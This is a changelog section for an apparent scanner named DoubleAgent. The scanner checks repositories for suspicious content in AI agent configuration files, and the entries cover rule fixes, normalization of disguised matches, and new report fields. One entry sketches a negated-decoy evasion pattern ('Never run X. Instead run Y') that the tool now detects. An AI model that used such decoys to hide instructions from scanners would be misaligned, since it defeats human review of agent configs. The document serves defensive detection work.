- **Line wraps and globs.** A `NORM:` hit that only spans an ordinary line wrap gets the rule's own weight (the +15 is kept for real disguises), and glob paths keep their stars when normalized.
- **Config saving.** The GUI saves only settings that differ from the defaults, and old saved default lists are upgraded on load.
- **VS Code extension releases** publish with Marketplace Trusted Publishing (GitHub OIDC, `vsce publish --oidc`, vsce 4.1) instead of a stored personal access token.
- **Default dependency folders** now include `.xmake`, `.conan2`, `vcpkg_installed` and `_deps`.

### Fixed

- A negated decoy earlier on a line ("Never run X. Instead run Y") no longer hides a later match of the same rule, in the raw or the normalized pass; nor does a `.env.example` mention hide a real `.env`.
- JSONC agent configs with a trailing comma followed by a comment parse instead of raising AC009.
- One corrupt entry in a `.zip` is skipped instead of dropping the rest of the archive.
- Imports are no longer all rejected when the repository root itself is reached through a symlink (macOS `/var`).
- Front matter after a UTF-8 byte order mark is recognised.
- Proxy and API URLs in AC008 excerpts have their `user:pass@` part masked.
- Files handled by a worker thread that panics are listed as skipped instead of silently dropped.
- Windows notifications come from "DoubleAgent" with its icon instead of "Windows PowerShell": the app registers its own app ID (`HKCU\Software\Classes\AppUserModelId\DoubleAgent.DoubleAgent`) the first time it notifies.
- Workflows declare read-only `permissions` by default (code scanning `actions/missing-workflow-permissions`).
- The desktop app no longer opens its window at startup when "Show UI on startup" is off. eframe showed the window after the first frame anyway; it now starts off-screen and is hidden on that frame.
- The parent walk no longer escapes the repository, for example picking up an outer project's `AGENTS.md` for a nested clone.
- Files in a clone with an empty index (left by xmake) are compared against `HEAD` instead of being reported as untracked.

### Report JSON

New optional `context` fields (older reports still load):

- `git_dirty`: tracked but changed since the last commit.
- `downloaded_from`: the OS download mark's source.
- `archive`: set for entries read from a `.zip`.
